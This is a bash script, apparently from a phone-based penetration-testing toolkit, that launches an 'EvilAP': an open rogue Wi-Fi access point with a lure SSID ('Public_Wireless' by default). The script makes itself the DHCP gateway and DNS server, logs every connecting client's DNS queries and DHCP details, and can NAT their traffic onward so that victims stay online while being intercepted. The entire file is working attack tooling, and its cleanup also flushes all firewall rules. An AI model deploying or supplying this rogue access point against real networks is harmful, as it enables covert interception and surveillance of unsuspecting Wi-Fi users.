#!/bin/bash
# Pwn Phone 2 EvilAP: external wlan1/airbase-ng OR internal wlan0/hostapd+dnsmasq

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
# shellcheck source=lib/common.sh
. "$SCRIPT_DIR/lib/common.sh"

EXT_IF=$(has_ext_wifi || true)
USE_INTERNAL=1
[ -n "$EXT_IF" ] && USE_INTERNAL=0

WIFI_WAS_ON=0
AP_PID=""
DHCP_PID=""
LOGFILE="$PWN2_CAP_DIR/wireless/evilap-$(date +%s).log"

cleanup() {
  trap - EXIT INT TERM HUP
  echo
  echo "[-] Stopping EvilAP and restoring Wi-Fi..."
  [ -n "$DHCP_PID" ] && kill "$DHCP_PID" 2>/dev/null || true
  [ -n "$AP_PID" ] && kill "$AP_PID" 2>/dev/null || true
  pkill -f "/tmp/pwn2_hostapd.conf" 2>/dev/null || true
  pkill -f "/tmp/pwn2_dnsmasq.conf" 2>/dev/null || true
  rm -f /tmp/pwn2_hostapd.conf /tmp/pwn2_dnsmasq.conf
  iptables --flush 2>/dev/null || true
  iptables -t nat --flush 2>/dev/null || true
  if [ "$USE_INTERNAL" -eq 1 ]; then
    ip addr flush dev wlan0 2>/dev/null || true
    ip link set wlan0 down 2>/dev/null || true
    [ "$WIFI_WAS_ON" -eq 1 ] && android_sh "svc wifi enable" >/dev/null 2>&1 || true
  else
    airmon-ng stop "${EXT_IF}mon" >/dev/null 2>&1 || airmon-ng stop mon0 >/dev/null 2>&1 || true
  fi
  echo "[+] Cleanup complete."
  exit 0
}
trap cleanup EXIT INT TERM HUP

pwn2_banner "EvilAP (SoftAP + DHCP)"
if [ "$USE_INTERNAL" -eq 1 ]; then
  echo "[i] Mode: Internal wlan0 (native hostapd + dnsmasq)"
else
  echo "[i] Mode: External USB $EXT_IF (airbase-ng + dnsmasq)"
fi

echo
echo "Select upstream Internet interface (or none for offline captive AP):"
echo "  1. rmnet_data0 (cellular data)"
echo "  2. eth0        (USB Ethernet)"
echo "  3. none        (offline EvilAP, no NAT)"
read -r -p "Choice [1-3, default 3]: " up_choice
case "$up_choice" in
  1) UP_IF="rmnet_data0" ;;
  2) UP_IF="eth0" ;;
  *) UP_IF="" ;;
esac

read -r -p "SSID [Public_Wireless]: " SSID
[ -z "$SSID" ] && SSID="Public_Wireless"

read -r -p "Channel [1-11, default 6]: " CH
case "$CH" in
  [1-9]|1[0-1]) ;;
  *) CH=6 ;;
esac

if [ "$USE_INTERNAL" -eq 1 ]; then
  if [ "$(android_sh 'settings get global wifi_on' 2>/dev/null)" = "1" ]; then
    WIFI_WAS_ON=1
    echo "[+] Switching off Android Wi-Fi for AP mode..."
    android_sh "svc wifi disable" >/dev/null 2>&1
    sleep 2
  fi
  cat > /tmp/pwn2_hostapd.conf <<EOF
interface=wlan0
driver=nl80211
ssid=$SSID
hw_mode=g
channel=$CH
auth_algs=1
ignore_broadcast_ssid=0
EOF
  hostapd -t /tmp/pwn2_hostapd.conf > "$LOGFILE" 2>&1 &
  AP_PID=$!
  sleep 2
  if ! kill -0 "$AP_PID" 2>/dev/null; then
    echo "[!] hostapd failed to start:"
    cat "$LOGFILE"
    cleanup
  fi
  AP_IF=wlan0
else
  airmon-ng start "$EXT_IF" >/dev/null 2>&1
  MON_IF="mon0"
  ip link show "${EXT_IF}mon" >/dev/null 2>&1 && MON_IF="${EXT_IF}mon"
  airbase-ng -c "$CH" -e "$SSID" -v "$MON_IF" > "$LOGFILE" 2>&1 &
  AP_PID=$!
  sleep 2
  AP_IF=at0
fi

ip addr flush dev "$AP_IF" 2>/dev/null || true
ip addr add 192.168.7.1/24 dev "$AP_IF"
ip link set "$AP_IF" up

cat > /tmp/pwn2_dnsmasq.conf <<EOF
interface=$AP_IF
bind-interfaces
dhcp-range=192.168.7.100,192.168.7.200,255.255.255.0,12h
dhcp-option=3,192.168.7.1
dhcp-option=6,192.168.7.1
log-queries
log-dhcp
log-facility=$LOGFILE
EOF
dnsmasq -k -C /tmp/pwn2_dnsmasq.conf >> "$LOGFILE" 2>&1 &
DHCP_PID=$!

echo 1 > /proc/sys/net/ipv4/ip_forward
if [ -n "$UP_IF" ]; then
  iptables -t nat -A POSTROUTING -o "$UP_IF" -j MASQUERADE
  echo "[+] NAT forwarding enabled via $UP_IF"
else
  echo "[i] Offline EvilAP running (no upstream NAT)"
fi

echo "[+] EvilAP UP on $AP_IF (SSID: $SSID, ch $CH, GW: 192.168.7.1)"
pwn2_tail_until_quit "$LOGFILE" cleanup
